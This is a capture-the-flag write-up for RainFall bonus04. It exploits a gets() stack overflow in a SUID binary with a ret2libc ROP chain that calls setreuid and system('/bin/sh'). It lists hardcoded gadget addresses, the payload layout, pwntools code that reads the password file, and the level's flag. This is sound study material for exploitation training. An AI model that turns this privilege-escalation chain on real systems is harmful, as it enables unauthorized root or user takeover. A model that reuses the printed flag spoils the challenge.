# RainFall bonus04 — `matrix` (no-canary gets ret2libc)

- **Goal**: Exploit the SUID binary `/home/bonus04/matrix` (SUID flagbonus04, uid 1031) to get a shell and read `/home/flagbonus04/.pass`.
- **Flag**: `d2wlrk7cuuruus7iwfayjdjaiwagj7dl`
- **Vulnerability**: `gets(buf)` in `handle_input` — a plain stack overflow (offset 120).
- **Technique**: overwrite the return address directly → `setreuid(1031,1031)` + `system("/bin/sh")` ROP.
- **Significance**: the elaborate **djb2 hash table is a decoy**. No canary → the most concise in the series.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| **Stack Canary** | **None** | overwrite the return address directly → no leak needed |
| NX | Enabled | ROP |
| **PIE** | **None** (0x400000) | binary addresses fixed |
| **RELRO** | **None** | GOT writable (unused — ROP is simpler) |
| ASLR | Disabled (`=0`) | libc fixed `0x7ffff7c00000` |

> **No canary + No PIE + No RELRO** = a textbook stack-overflow environment.

---

## 2. Structure & Vulnerability

`init_table`'s djb2 hash table / `insert` / `lookup` are **all a decoy** — irrelevant to the exploit.

```c
// handle_input:  (main -> init_table -> print_banner -> handle_input)
char buf[...];                   // rbp-0x70
gets(buf);                       // (1) unbounded overflow, no canary
if      (strncmp(buf, "GET", 4)==0) lookup(...);
else if (strncmp(buf, "SET", 4)==0) insert(...);
else    puts("unknown command");
return;                          // (2) branch via the overwritten return address
```

Return address = `rbp+0x8` → **0x78 = 120 bytes** from the buffer. No canary, so overwrite it directly.

### Stack diagram — frame of `handle_input` at `gets()` (no canary)

```
 high addr ┌────────────────────────┐
 off 0x78  │ ROP chain               │ ◄── setreuid(1031,1031); system("/bin/sh")
           ├────────────────────────┤ ◄── return address
           │ saved RBP + slack  (8)   │ ◄──┐ b"A"*0x78
 rbp-0x70  │ buf           (112)      │ ◄──┘ gets() ▲   (first 4B ≠ "GET"/"SET"
 low addr  └────────────────────────┘        → "unknown command" → normal return → ROP)

payload = b"A"*0x78 + rop
```

No canary + No PIE + No RELRO: the overwritten return address jumps straight into
the libc chain. The elaborate djb2 hash table is a decoy — this `gets` is the bug.
Make the first 4 bytes differ from the commands (`"AAAA"`) → `unknown command` → **normal return** → ROP.

---

## 3. ROP Chain (`main` has no `setreuid` → do it directly)

```
setreuid(1031, 1031)
pop rdi ; &"/bin/sh"
system                      (0 alignment rets here)
```
**Full payload**: `b"A"*0x78 + ROP` → a single `gets` input.

- No PIE + ASLR off → all libc addresses **hardcoded**: `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`.
- No canary, so no leak/flakiness — a clean single-shot. `gets` payload is `0x0a`-free; alignment is hardcoded 0. Delivery: pwntools + SSH.

---

## 4. Attack chain

```
gets(rbp-0x70) <- "A"*120 + ROP   (no canary: return address directly)
  "AAAA..." -> "unknown command" -> handle_input returns
return -> setreuid(1031,1031); pop rdi &"/bin/sh"; system
  -> cat /home/flagbonus04/.pass
```

---

## 5. Likely Q&A

- **The real vuln?** → Not the hash table but the `gets` BOF in `handle_input` (offset 120). The elaborate data structure is a decoy.
- **Why no leak?** → No canary + No PIE + ASLR off → all addresses fixed, just `padding + ROP`.
- **Why return without crashing?** → First 4B made non-command → `unknown command` path → normal `ret`.

## 6. Stack 16-byte alignment — the one-bit `ret` knob

**Symptom.** With an extra alignment gadget in the chain:
```python
rop += p64(RET_GADGET)   # this line present
```
login OK, `setreuid` runs — but **the shell never spawns and the process hits EOF with no crash message**. Commenting this line out (0 alignment `ret`s) spawns the shell.

**Cause — 16-byte alignment.** `system()` internally uses SSE instructions such as `movaps`, which **require their operand to be 16-byte aligned**. The x86-64 ABI guarantees "on entry via `call`, the stack is aligned", but **ROP enters via `ret`**, so the alignment responsibility is pushed onto the payload.

**What one `ret` does.** There are only two alignment states (aligned ≡0 / misaligned ≡8, mod 16). Every ROP slot is 8 bytes, so a single `ret` moves RSP by 8 = **flips the alignment parity once**. `matrix` is **already aligned**; an `ret` borrowed from the level07 recipe would **break** alignment → instant death inside `system`'s `movaps`.

(Per binary: level06 = 0, level07 = 1, bonus03/04/05 = 0 is correct. The parity is fixed by the vulnerable frame size and the number of push/ret hops taken to reach `system`.)

**Termination is a CPU exception, not a watchdog.** No monitor or security guard detects and kills it — the **CPU itself** raises a **#GP (General Protection) exception** because an unaligned `movaps` is illegal, and the **kernel converts it to SIGSEGV**. This differs from an ordinary segfault (bad **address** → #PF): here the address is valid, the instruction is simply **illegal at that alignment**.

| Case | Cause | CPU exception |
| --- | --- | --- |
| Ordinary segfault | bad address access | #PF |
| This alignment crash | address valid, alignment rule violated | #GP |

> **Bottom line**: `system` requires 16-byte alignment → one `ret` shifts RSP by 8 and toggles alignment. `matrix` starts aligned, so adding that `ret` misaligns it and `system`'s `movaps` makes the CPU throw #GP (kernel → SIGSEGV). Alignment is a per-binary **1-bit knob** — hardcoded to **0 `ret`s** here; add one only if `system` segfaults.

---

## 7. Cleanup — bounded recv, explicit close

`matrix` has **no canary**, so the payload is never truncated and `system`'s shell spawns reliably. The exploit still uses the shared robust ending so cleanup can never hang on a live remote process:
```python
sleep(0.5)                            # let system()'s shell spawn
io.sendline(b'cat /home/flagbonus04/.pass')
print(io.recvrepeat(2).decode(errors='replace'))   # hard 2s cap, no EOF-wait
io.close()                            # close explicitly so cleanup can't hang
```
`recvrepeat(2)` caps the read at 2 seconds and never waits for EOF (unlike `recvall`, which keeps receiving while data arrives), so even if something left the remote process alive and talking the run cannot hang. This is the same ending bonus03/bonus05 **need** because of their flaky `0x0a` canary; bonus04 adopts it for consistency.

---

## References
- `gets` hazard: https://man7.org/linux/man-pages/man3/gets.3.html
- ret2libc: https://ir0nstone.gitbook.io/notes/binexp/stack/return-oriented-programming/ret2libc
- djb2 hash: http://www.cse.yorku.ca/~oz/hash.html

> **Fact-check**: offset (120), libc addresses, flagbonus04 uid (1031) — measured on this machine (ASLR off, glibc 2.39).
